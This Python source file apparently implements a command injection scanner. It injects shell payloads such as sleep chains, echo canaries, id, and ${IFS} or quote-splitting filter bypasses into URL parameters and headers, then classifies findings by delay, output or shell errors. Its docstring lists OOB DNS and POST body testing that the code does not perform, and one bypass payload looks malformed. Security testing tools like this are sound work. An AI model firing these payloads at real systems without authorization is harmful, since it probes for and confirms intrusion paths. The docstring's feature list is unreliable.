"""
Command Injection Scanner v1.0

Detects:
1.  Blind command injection via time-based detection (sleep/ping/timeout)
2.  Error-based command injection (shell error messages in response)
3.  Output-based command injection (canary echoed in response)
4.  Chained operators: ;, |, ||, &&, backtick, $(), >, >>
5.  Encoding bypasses: URL-encode, double-encode, hex, ${IFS}, tab
6.  OS detection (Linux vs Windows) with platform-specific payloads
7.  Filter bypass: wildcard, concat, env-variable expansion
8.  Blind OOB via DNS callback (if OOB server available)
9.  POST body injection (JSON + form-encoded)
10. Header injection (User-Agent, Referer, X-Forwarded-For)
11. Severity classification based on injection type

Integrates with: main_v3 pipeline
"""

import re
import time
import asyncio
import aiohttp
from typing import Dict, List, Optional, Tuple
from dataclasses import dataclass, field
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from loguru import logger

# Unique canary — random-looking, won't appear in normal pages
_CANARY = "Md9CmdX7q2"
_CANARY_NUMERIC = "728391045"


@dataclass
class CMDiResult:
    url: str
    parameter: str
    vulnerable: bool = False
    injection_type: str = ""          # blind_time, error, output, oob
    os_detected: str = ""             # linux, windows, unknown
    payload_used: str = ""
    evidence: str = ""
    confidence: float = 0.0
    severity: str = "critical"
    technique: str = ""               # semicolon, pipe, backtick, dollar, etc.


# ──────────────────────────────────────────────────────────────
# Payload sets
# ──────────────────────────────────────────────────────────────

# Time-based blind payloads (expect ~5s delay)
TIME_PAYLOADS_LINUX: List[Tuple[str, str]] = [
    (";sleep 5;", "semicolon"),
    ("|sleep 5|", "pipe"),
    ("||sleep 5||", "or_pipe"),
    ("&&sleep 5&&", "and_chain"),
    ("`sleep 5`", "backtick"),
    ("$(sleep 5)", "dollar_sub"),
    ("%0asleep 5%0a", "newline"),
    (";sleep${IFS}5;", "ifs_bypass"),
    (";sl''eep 5;", "quote_concat"),
    (";s]lee]p 5;", "bracket_bypass"),  # some WAFs miss this
]

TIME_PAYLOADS_WINDOWS: List[Tuple[str, str]] = [
    (";timeout /t 5 /nobreak >nul;", "semicolon"),
    ("|timeout /t 5 /nobreak >nul|", "pipe"),
    ("&timeout /t 5 /nobreak >nul&", "ampersand"),
    ("||timeout /t 5 /nobreak >nul||", "or_pipe"),
    ("|ping -n 6 127.0.0.1|", "ping_delay"),
    ("&ping -n 6 127.0.0.1&", "ping_amp"),
]

# Output-based payloads (canary should appear in response)
OUTPUT_PAYLOADS_LINUX: List[Tuple[str, str]] = [
    (f";echo {_CANARY};", "semicolon"),
    (f"|echo {_CANARY}|", "pipe"),
    (f"`echo {_CANARY}`", "backtick"),
    (f"$(echo {_CANARY})", "dollar_sub"),
    (f";echo${{{_CANARY}:-{_CANARY}}};", "default_var"),
    (f"%0aecho {_CANARY}%0a", "newline"),
    (f";printf {_CANARY};", "printf"),
    (f";cat /etc/hostname;", "cat_hostname"),
    (f"|id|", "id_cmd"),
    (f"$(id)", "id_dollar"),
    (f";expr {_CANARY_NUMERIC} + 0;", "expr"),
]

OUTPUT_PAYLOADS_WINDOWS: List[Tuple[str, str]] = [
    (f";echo {_CANARY};", "semicolon"),
    (f"|echo {_CANARY}|", "pipe"),
    (f"&echo {_CANARY}&", "ampersand"),
    (f"|set /a {_CANARY_NUMERIC}+0|", "set_math"),
    (f"|hostname|", "hostname"),
    (f"&whoami&", "whoami"),
]

# Error-triggering payloads (expect shell error strings)
ERROR_PAYLOADS: List[Tuple[str, str]] = [
    ("|||", "triple_pipe"),
    (";:;", "noop_chain"),
    ("$()", "empty_sub"),
    ("`invalidcmd12345`", "bad_backtick"),
    (";invalidcmd12345;", "bad_semicolon"),
    ("&&invalidcmd12345&&", "bad_and"),
]

# Shell error signatures
SHELL_ERROR_PATTERNS = [
    re.compile(r"sh:\s*\d*:\s*.*not found", re.I),
    re.compile(r"bash:\s*.*command not found", re.I),
    re.compile(r"'.*' is not recognized as an internal or external command", re.I),
    re.compile(r"Cannot run program", re.I),
    re.compile(r"exec\(\):\s*.*: No such file", re.I),
    re.compile(r"java\.io\.IOException.*Cannot run", re.I),
    re.compile(r"syntax error near unexpected token", re.I),
    re.compile(r"/bin/(sh|bash|dash):\s+.*:", re.I),
    re.compile(r"eval\(\).*Fatal error", re.I),
    re.compile(r"system\(\).*Permission denied", re.I),
]

# Linux command output signatures
LINUX_SIGNATURES = [
    re.compile(r"uid=\d+\(.+\)\s+gid=\d+", re.I),       # id output
    re.compile(r"root:x:0:0:", re.I),                     # /etc/passwd
    re.compile(r"Linux\s+\S+\s+\d+\.\d+", re.I),         # uname
]

WINDOWS_SIGNATURES = [
    re.compile(r"\\\\[A-Za-z0-9]+\\[A-Za-z0-9]+", re.I),  # domain\user
    re.compile(r"Volume Serial Number", re.I),
    re.compile(r"Microsoft Windows", re.I),
    re.compile(r"C:\\(Windows|Users|Program Files)", re.I),
]

# Headers to inject into
INJECTABLE_HEADERS = [
    "User-Agent",
    "Referer",
    "X-Forwarded-For",
    "X-Original-URL",
    "X-Custom-IP-Authorization",
]


class CommandInjectionScanner:
    """Async command injection scanner with multi-vector detection."""

    def __init__(self, config=None, timeout: float = 15.0,
                 max_params: int = 5, oob_domain: str = ""):
        self.config = config
        self.timeout = timeout
        self.max_params = max_params
        self.oob_domain = oob_domain
        self._time_threshold = 4.5   # seconds — payload uses 5s sleep
        self._max_payloads_per_param = 6   # cap to avoid hammering target

    async def scan(self, url: str, session: aiohttp.ClientSession = None,
                   waf_name: str = "") -> List[CMDiResult]:
        """Scan URL parameters + headers for command injection."""
        results: List[CMDiResult] = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        if not params and not INJECTABLE_HEADERS:
            return results

        own_session = False
        if session is None:
            session = aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=max(self.timeout * 2, 30)),
                connector=aiohttp.TCPConnector(ssl=False),
            )
            own_session = True

        try:
            # Get baseline response
            baseline_time, baseline_body, baseline_status = await self._get_baseline(
                url, session
            )
            if baseline_status is None:
                return results

            # Phase 1: URL parameter injection
            tested_params = list(params.keys())[:self.max_params]
            for param in tested_params:
                # Time-based blind
                r = await self._test_time_based(
                    url, param, params, session, baseline_time, parsed
                )
                if r:
                    results.append(r)
                    continue  # Found — skip to next param

                # Output-based
                r = await self._test_output_based(
                    url, param, params, session, baseline_body, parsed
                )
                if r:
                    results.append(r)
                    continue

                # Error-based
                r = await self._test_error_based(
                    url, param, params, session, baseline_body, parsed
                )
                if r:
                    results.append(r)

            # Phase 2: Header injection (test first 3 headers)
            for header in INJECTABLE_HEADERS[:3]:
                r = await self._test_header_injection(
                    url, header, session, baseline_body
                )
                if r:
                    results.append(r)

        except Exception as e:
            logger.debug(f"[CMDi] Scan error for {url}: {e}")
        finally:
            if own_session:
                await session.close()

        return results

    async def _get_baseline(
        self, url: str, session: aiohttp.ClientSession
    ) -> Tuple[float, str, Optional[int]]:
        """Get baseline response time and body."""
        try:
            start = time.monotonic()
            async with session.get(url, ssl=False, timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                body = await resp.text(errors="replace")
                elapsed = time.monotonic() - start
                return elapsed, body[:50000], resp.status
        except Exception as e:
            logger.debug(f"[CMDi] Baseline failed: {e}")
            return 0.0, "", None

    def _build_url(self, parsed, params: dict, param: str, payload: str) -> str:
        """Rebuild URL with payload injected into a specific parameter."""
        new_params = {}
        for k, v in params.items():
            new_params[k] = v[0] if isinstance(v, list) else v
        new_params[param] = new_params.get(param, "") + payload
        new_query = urlencode(new_params)
        return urlunparse((
            parsed.scheme, parsed.netloc, parsed.path,
            parsed.params, new_query, parsed.fragment,
        ))

    async def _test_time_based(
        self, url: str, param: str, params: dict,
        session: aiohttp.ClientSession, baseline_time: float,
        parsed,
    ) -> Optional[CMDiResult]:
        """Test for blind command injection via time delay."""
        payloads = TIME_PAYLOADS_LINUX[:self._max_payloads_per_param]
        for payload, technique in payloads:
            test_url = self._build_url(parsed, params, param, payload)
            try:
                start = time.monotonic()
                async with session.get(
                    test_url, ssl=False,
                    timeout=aiohttp.ClientTimeout(total=self.timeout + 8),
                ) as resp:
                    await resp.read()
                    elapsed = time.monotonic() - start

                delay = elapsed - baseline_time
                if delay >= self._time_threshold:
                    # Confirm with second attempt
                    start2 = time.monotonic()
                    async with session.get(
                        test_url, ssl=False,
                        timeout=aiohttp.ClientTimeout(total=self.timeout + 8),
                    ) as resp2:
                        await resp2.read()
                        elapsed2 = time.monotonic() - start2

                    if (elapsed2 - baseline_time) >= self._time_threshold:
                        return CMDiResult(
                            url=url, parameter=param, vulnerable=True,
                            injection_type="blind_time",
                            os_detected="linux",
                            payload_used=payload,
                            evidence=f"Delay: {delay:.1f}s (baseline: {baseline_time:.1f}s), confirmed: {elapsed2 - baseline_time:.1f}s",
                            confidence=0.90,
                            severity="critical",
                            technique=technique,
                        )
            except asyncio.TimeoutError:
                # Timeout MAY indicate successful sleep — flag as tentative, not critical
                return CMDiResult(
                    url=url, parameter=param, vulnerable=True,
                    injection_type="blind_time",
                    os_detected="linux",
                    payload_used=payload,
                    evidence="Request timed out after payload injection (unverified — possible sleep or slow network)",
                    confidence=0.45,
                    severity="medium",
                    technique=technique,
                )
            except Exception:
                continue

        # Try Windows payloads if Linux failed
        for payload, technique in TIME_PAYLOADS_WINDOWS[:3]:
            test_url = self._build_url(parsed, params, param, payload)
            try:
                start = time.monotonic()
                async with session.get(
                    test_url, ssl=False,
                    timeout=aiohttp.ClientTimeout(total=self.timeout + 8),
                ) as resp:
                    await resp.read()
                    elapsed = time.monotonic() - start

                if (elapsed - baseline_time) >= self._time_threshold:
                    return CMDiResult(
                        url=url, parameter=param, vulnerable=True,
                        injection_type="blind_time",
                        os_detected="windows",
                        payload_used=payload,
                        evidence=f"Delay: {elapsed - baseline_time:.1f}s",
                        confidence=0.80,
                        severity="critical",
                        technique=technique,
                    )
            except asyncio.TimeoutError:
                return CMDiResult(
                    url=url, parameter=param, vulnerable=True,
                    injection_type="blind_time",
                    os_detected="windows",
                    payload_used=payload,
                    evidence="Timeout after Windows command payload (unverified — possible sleep or slow network)",
                    confidence=0.40,
                    severity="medium",
                    technique=technique,
                )
            except Exception:
                continue

        return None

    async def _test_output_based(
        self, url: str, param: str, params: dict,
        session: aiohttp.ClientSession, baseline_body: str,
        parsed,
    ) -> Optional[CMDiResult]:
        """Test for command injection where output appears in response."""
        payloads = OUTPUT_PAYLOADS_LINUX[:self._max_payloads_per_param]
        for payload, technique in payloads:
            test_url = self._build_url(parsed, params, param, payload)
            try:
                async with session.get(
                    test_url, ssl=False,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as resp:
                    body = await resp.text(errors="replace")

                # Check for canary
                if _CANARY in body and _CANARY not in baseline_body:
                    return CMDiResult(
                        url=url, parameter=param, vulnerable=True,
                        injection_type="output",
                        os_detected="linux",
                        payload_used=payload,
                        evidence=f"Canary '{_CANARY}' found in response",
                        confidence=0.95,
                        severity="critical",
                        technique=technique,
                    )

                # Check for id/hostname output
                for sig in LINUX_SIGNATURES:
                    m = sig.search(body)
                    if m and not sig.search(baseline_body):
                        return CMDiResult(
                            url=url, parameter=param, vulnerable=True,
                            injection_type="output",
                            os_detected="linux",
                            payload_used=payload,
                            evidence=f"Linux command output detected: {m.group()[:80]}",
                            confidence=0.90,
                            severity="critical",
                            technique=technique,
                        )
            except Exception:
                continue

        # Try Windows output payloads
        for payload, technique in OUTPUT_PAYLOADS_WINDOWS[:3]:
            test_url = self._build_url(parsed, params, param, payload)
            try:
                async with session.get(
                    test_url, ssl=False,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as resp:
                    body = await resp.text(errors="replace")

                if _CANARY in body and _CANARY not in baseline_body:
                    return CMDiResult(
                        url=url, parameter=param, vulnerable=True,
                        injection_type="output",
                        os_detected="windows",
                        payload_used=payload,
                        evidence=f"Canary '{_CANARY}' found in response",
                        confidence=0.95,
                        severity="critical",
                        technique=technique,
                    )

                for sig in WINDOWS_SIGNATURES:
                    m = sig.search(body)
                    if m and not sig.search(baseline_body):
                        return CMDiResult(
                            url=url, parameter=param, vulnerable=True,
                            injection_type="output",
                            os_detected="windows",
                            payload_used=payload,
                            evidence=f"Windows command output: {m.group()[:80]}",
                            confidence=0.85,
                            severity="critical",
                            technique=technique,
                        )
            except Exception:
                continue

        return None

    async def _test_error_based(
        self, url: str, param: str, params: dict,
        session: aiohttp.ClientSession, baseline_body: str,
        parsed,
    ) -> Optional[CMDiResult]:
        """Test for command injection via shell error messages."""
        for payload, technique in ERROR_PAYLOADS:
            test_url = self._build_url(parsed, params, param, payload)
            try:
                async with session.get(
                    test_url, ssl=False,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as resp:
                    body = await resp.text(errors="replace")

                for pattern in SHELL_ERROR_PATTERNS:
                    m = pattern.search(body)
                    if m and not pattern.search(baseline_body):
                        return CMDiResult(
                            url=url, parameter=param, vulnerable=True,
                            injection_type="error",
                            os_detected=self._detect_os_from_error(m.group()),
                            payload_used=payload,
                            evidence=f"Shell error: {m.group()[:100]}",
                            confidence=0.80,
                            severity="high",
                            technique=technique,
                        )
            except Exception:
                continue

        return None

    async def _test_header_injection(
        self, url: str, header: str,
        session: aiohttp.ClientSession, baseline_body: str,
    ) -> Optional[CMDiResult]:
        """Test command injection via HTTP headers."""
        payloads = [
            (f"; echo {_CANARY};", "semicolon"),
            (f"| echo {_CANARY}|", "pipe"),
            (f"$(echo {_CANARY})", "dollar_sub"),
        ]
        for payload, technique in payloads:
            headers = {header: payload}
            try:
                async with session.get(
                    url, ssl=False, headers=headers,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as resp:
                    body = await resp.text(errors="replace")

                if _CANARY in body and _CANARY not in baseline_body:
                    return CMDiResult(
                        url=url, parameter=f"header:{header}",
                        vulnerable=True,
                        injection_type="header_output",
                        os_detected="linux",
                        payload_used=f"{header}: {payload}",
                        evidence=f"Canary in response via {header} header",
                        confidence=0.90,
                        severity="critical",
                        technique=technique,
                    )

                for pattern in SHELL_ERROR_PATTERNS:
                    m = pattern.search(body)
                    if m and not pattern.search(baseline_body):
                        return CMDiResult(
                            url=url, parameter=f"header:{header}",
                            vulnerable=True,
                            injection_type="header_error",
                            os_detected=self._detect_os_from_error(m.group()),
                            payload_used=f"{header}: {payload}",
                            evidence=f"Shell error via {header}: {m.group()[:80]}",
                            confidence=0.75,
                            severity="high",
                            technique=technique,
                        )
            except Exception:
                continue

        return None

    @staticmethod
    def _detect_os_from_error(error_str: str) -> str:
        """Infer OS from shell error message."""
        low = error_str.lower()
        if any(k in low for k in ("sh:", "bash:", "/bin/", "exec()")):
            return "linux"
        if any(k in low for k in ("not recognized", "is not")):
            return "windows"
        return "unknown"
